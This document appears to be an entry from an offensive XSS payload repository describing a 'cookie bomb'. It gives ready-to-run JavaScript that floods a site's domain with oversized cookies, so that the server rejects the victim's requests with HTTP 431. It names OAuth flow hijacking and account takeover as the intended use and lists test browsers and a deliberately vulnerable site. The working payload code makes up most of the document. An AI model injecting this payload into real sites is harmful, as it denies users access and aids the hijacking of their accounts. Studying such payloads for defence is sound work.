# [UNAUTHN/AUTHN] Cookie Bomb

<p align="justify">This payload denies access to a website or any part(s) of it, on the client side (i.e. causes a full/partial client-side Denial-of-Service (DoS) condition).</p>

<p align="justify">This is achieved by creating multiple junk cookies on the client side with very long values (each below the cookie size limit, which is around 4KB). Once the web browser issues an HTTP request to the affected website/endpoint, along with these cookies, the web server rejects it and responds with the <code>431 Request Header Fields Too Large</code> HTTP status code. Effectively, this denies the web browser access to the requested resource (i.e. causes a DoS condition; client side only).</p>

<p align="justify">The DoS condition persists as long as the junk cookies are stored on the client side. Once they are removed from the web browser's cache, the affected resource will be accessible again from the client side (i.e. from that particular web browser).</p>

Typical use case scenarios:
* OAuth flow hijacking
    * idea: [leverage OAuth login to obtain OAuth token](https://medium.com/@danielbelay/day-7-drag-drop-xss-cookie-bomb-for-oauth-hijacking-a9b828cd9c54)
    * IMPACT:
        * Account Take Over (ATO)
            * CVSS-Confidentiality: MEDIUM/HIGH
            * CVSS-Integrity: MEDIUM/HIGH

## Code

```
function cookieBomb() {
  const cookieCount = 50;            // ADJUST, IF REQUIRED
  const cookieLength = 4000;         // ADJUST, IF REQUIRED
  const cookiePath = '/';            // ADJUST, IF REQUIRED
  const cookieDomain = window.document.domain;   // ADJUST, IF REQUIRED
  const cookieExpiryMinutes = 10;    // ADJUST, IF REQUIRED
  const cookieNameBase = 'cookie';   // ADJUST, IF REQUIRED
  let cookiePostfix = '';            // ADJUST, IF REQUIRED
  if (location.protocol == 'https:') {
    cookiePostfix += ' Secure;';
  }
  function setCookie(inputCookieName, inputCookieValue, inputCookiePath, inputCookieDomain, inputCookieExpiryMinutes, inputCookiePostfix) {
    const cookieExpiry = new Date(+ new Date() + inputCookieExpiryMinutes * 60 * 1000);
    document.cookie = inputCookieName + '=' + inputCookieValue + '; path=' + inputCookiePath + '; domain=' + inputCookieDomain + '; expires=' + cookieExpiry.toUTCString() + ';' + inputCookiePostfix;
  }
  function setCookieBomb(inputCookieName, inputCookieCount, inputCookieLength, inputCookiePath, inputCookieDomain, inputCookieExpiryMinutes, inputCookiePostfix) {
    const cookieValue = 'A'.repeat(inputCookieLength);
    for(let index=0; index<inputCookieCount; index++) {
      setCookie(inputCookieName + index, cookieValue, inputCookiePath, inputCookieDomain, inputCookieExpiryMinutes, inputCookiePostfix);
    }
  }
  setCookieBomb(cookieNameBase, cookieCount, cookieLength, cookiePath, cookieDomain, cookieExpiryMinutes, cookiePostfix);
  displayLogMsg('COOKIE BOMB PLANTED');
}
```

## Test Environment

### Web Browsers (20261207)

* [x] Mozilla Firefox 161.0.1 (64-bit)
* [x] Google Chrome 158.0.8127.108 (64-bit)
* [x] Microsoft Edge 158.0.4370.61 (64-bit)

### Vulnerable Page

http://testphp.vulnweb.com

## Screenshot

<p align="center">
  <kbd>
    <picture>
      <source media="" srcset="https://raw.githubusercontent.com/lighthouseitsecurity/weaponizedXSS/refs/heads/main/02_advanced/01_jsGadgets/02_cookieBomb/01_screenshots/cookieBomb_-_endpoint_DoS_-_1-1.png">
      <img src="https://raw.githubusercontent.com/lighthouseitsecurity/weaponizedXSS/refs/heads/main/02_advanced/01_jsGadgets/02_cookieBomb/01_screenshots/cookieBomb_-_endpoint_DoS_-_1-1.png">
    </picture>
  </kbd>
</p>

## Video

https://github.com/user-attachments/assets/ae8f7205-a757-401f-8240-7b9b1002c775
